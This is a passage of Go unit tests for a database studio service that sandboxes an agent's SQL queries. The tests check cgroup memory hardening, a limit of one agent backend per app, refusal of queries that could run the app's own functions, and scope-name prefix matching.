		{"MemoryHigh but swap allowed (re-review RS1)", "268435456", "4242\n", "max", false, false},
		{"MemoryHigh, swap not accounted", "268435456", "4242\n", "-", false, false},
		{"no scope", "", "", "0", false, false},
		{"MemoryHigh max (none)", "max", "4242\n", "0", false, false},
		{"another process's scope", "268435456", "999\n", "0", false, false},
		{"a data node: its backend is not here", "268435456", "4242\n", "0", true, false},
	} {
		mk(c.high, c.procs, c.swap)
		code, r, body := try(c.remote)
		if c.ok != (code == 200) || !c.ok && (r.Error == nil || r.Error.Code != "host_not_hardened") {
			t.Errorf("%s: %d %s", c.name, code, body)
		}
		if !c.ok && !c.remote && (!strings.Contains(body, "pg_overcommit=on") || !strings.Contains(body, "MemoryHigh")) {
			t.Errorf("%s: the hint names one way only: %s", c.name, body)
		}
	}
	// the root agent makes the scope a moment after the connection: waited for
	mk("", "", "-")
	go func() {
		time.Sleep(100 * time.Millisecond)
		os.MkdirAll(scope, 0o755)
		os.WriteFile(scope+"/memory.swap.max", []byte("0\n"), 0o644)
		os.WriteFile(scope+"/cgroup.procs", []byte("4242\n"), 0o644)
		os.WriteFile(scope+"/memory.high", []byte("268435456\n"), 0o644)
	}()
	if code, _, body := try(false); code != 200 {
		t.Errorf("scope made late: %s", body)
	}
}

// Review RB1: one live agent backend per app. Another agent scope with processes is asked to end
// (pg_terminate_backend); still there after the wait: busy (409), nothing of the request runs; a
// dashboard backend's scope (no memory.high) does not count
func TestAgentOneBackendPerApp(t *testing.T) {
	dir := t.TempDir()
	scope := func(pid, high, procs string) string {
		d := dir + "/tando-shop-studiodb-" + pid + ".scope"
		os.MkdirAll(d, 0o755)
		if high != "" {
			os.WriteFile(d+"/memory.high", []byte(high+"\n"), 0o644)
		}
		os.WriteFile(d+"/cgroup.procs", []byte(procs), 0o644)
		return d
	}
	own := scope("4242", "268435456", "4242\n") // this session's own backend
	os.WriteFile(own+"/memory.swap.max", []byte("0\n"), 0o644)
	run := func() (*fakeDB, int, string) {
		f := (&agentFake{exts: []string{"plpgsql"}}).db()
		s, err := New(context.Background(), Config{App: "shop", Host: "prod", Admin: "admin", Role: "tando_shop", Database: "tando_shop",
			Password: "pw", Port: port, Idle: time.Hour, Out: io.Discard, Log: io.Discard, Dial: func(context.Context) (DB, error) { return f, nil },
			Agent: &Policy{}, CgroupRoot: dir, MemWait: 50 * time.Millisecond, BusyWait: 300 * time.Millisecond})
		if err != nil {
			t.Fatal(err)
		}
		code, _, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1"})
		return f, code, body
	}
	scope("5000", "max", "5000\n") // a dashboard backend: not counted
	if _, code, body := run(); code != 200 {
		t.Fatalf("a dashboard backend counted: %d %s", code, body)
	}
	stuck := scope("777", "268435456", "777\n")
	f, code, body := run()
	if code != 409 || !strings.Contains(body, `"busy"`) || userRan(f, "SELECT 1") || !strings.Contains(strings.Join(f.Calls(), "\n"), termSQL) {
		t.Fatalf("a stuck agent backend: %d %s\n%v", code, body, f.Calls())
	}
	go func() { time.Sleep(100 * time.Millisecond); os.WriteFile(stuck+"/cgroup.procs", nil, 0o644) }()
	if _, code, body := run(); code != 200 {
		t.Fatalf("it ended within the wait: %d %s", code, body)
	}
}

func n2p(s string) *string { return &s }

// Re-review RS4: while the app defines an operator, a cast or a domain check that runs one of its
// own functions (no name shows), every agent query is refused; RN5: a column named like an app
// function is fine, a call of it is not
func TestAgentAppCode(t *testing.T) {
	for _, k := range [][2]string{{"operator", "###"}, {"cast", "text to app_type"}, {"domain", "app_domain"}} {
		f := (&agentFake{exts: []string{"plpgsql"}, code: k}).db()
		s := newAgent(t, f, &Policy{}, 30*time.Second)
		code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1 ### 2"})
		if code != 403 || r.Error == nil || r.Error.Code != "scope" || !strings.Contains(body, k[0]) || len(f.explains) != 0 {
			t.Errorf("%v: %d %s", k, code, body)
		}
	}
	f := (&agentFake{exts: []string{"plpgsql"}, funcs: []string{"status"}}).db()
	s := newAgent(t, f, &Policy{}, 30*time.Second)
	if code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT status, count(*) FROM orders GROUP BY status"}); code != 200 || r.Error != nil {
		t.Errorf("a column named like an app function: %d %s", code, body)
	}
	if code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT status(o) FROM orders o"}); code != 200 || r.Error == nil || r.Error.Code != "scope" {
		t.Errorf("a call of it: %d %s", code, body)
	}
}

// Re-review RN3: the app-function condition counts an extension's member as allowed only when a
// superuser owns it (ALTER EXTENSION ... ADD FUNCTION by the app does not make it so)
func TestAppFuncsCondition(t *testing.T) {
	if !strings.Contains(appFuncs, "rolsuper") || !strings.Contains(appFuncs, "'e'") {
		t.Fatal(appFuncs)
	}
	if !strings.Contains(funcSQL, appFuncs) || !strings.Contains(codeSQL, appFuncs) {
		t.Fatal("funcSQL and codeSQL must share appFuncs")
	}
}

// Re-review RS2-2: the fake check is case-insensitive ("TANDO".memory_strict) and reads the source
func TestMemSQLCaseAndSource(t *testing.T) {
	if !strings.Contains(memSQL, "pg_catalog.lower(c)") || !strings.Contains(memSQL, "pg_settings") || !strings.Contains(memSQL, "s.source") {
		t.Fatal(memSQL)
	}
}

// Re-review 2 NIT: app foo's scopes only (not app foo-studiodb-x's); such a name gets a clear refusal
func TestAgentScopePrefix(t *testing.T) {
	dir := t.TempDir()
	mk := func(name string) string {
		d := dir + "/" + name
		os.MkdirAll(d, 0o755)
		os.WriteFile(d+"/memory.high", []byte("268435456\n"), 0o644)
		os.WriteFile(d+"/cgroup.procs", []byte("777\n"), 0o644)
		return d
	}
	mk("tando-shop-studiodb-x-studiodb-777.scope")
	s := &Studio{cfg: Config{App: "shop", CgroupRoot: dir}}
	if got := s.otherAgentBackends(4242); len(got) != 0 {
		t.Fatalf("another app's scope counted: %v", got)
	}
	mk("tando-shop-studiodb-778.scope")
	if got := s.otherAgentBackends(4242); len(got) != 1 {
		t.Fatalf("its own: %v", got)
	}
	f := (&agentFake{exts: []string{"plpgsql"}}).db()
	a, err := New(context.Background(), Config{App: "shop-studiodb-x", Host: "prod", Admin: "admin", Role: "tando_shop", Database: "tando_shop",
		Password: "pw", Port: port, Idle: time.Hour, Out: io.Discard, Log: io.Discard, Dial: func(context.Context) (DB, error) { return f, nil },
		Agent: &Policy{}, Overcommit: "2", CgroupRoot: dir})
	if err != nil {
		t.Fatal(err)
	}
	if code, _, body := agentQuery(t, a, map[string]any{"sql": "SELECT 1"}); code != 403 || !strings.Contains(body, "-studiodb-") {
		t.Errorf("%d %s", code, body)
	}
}
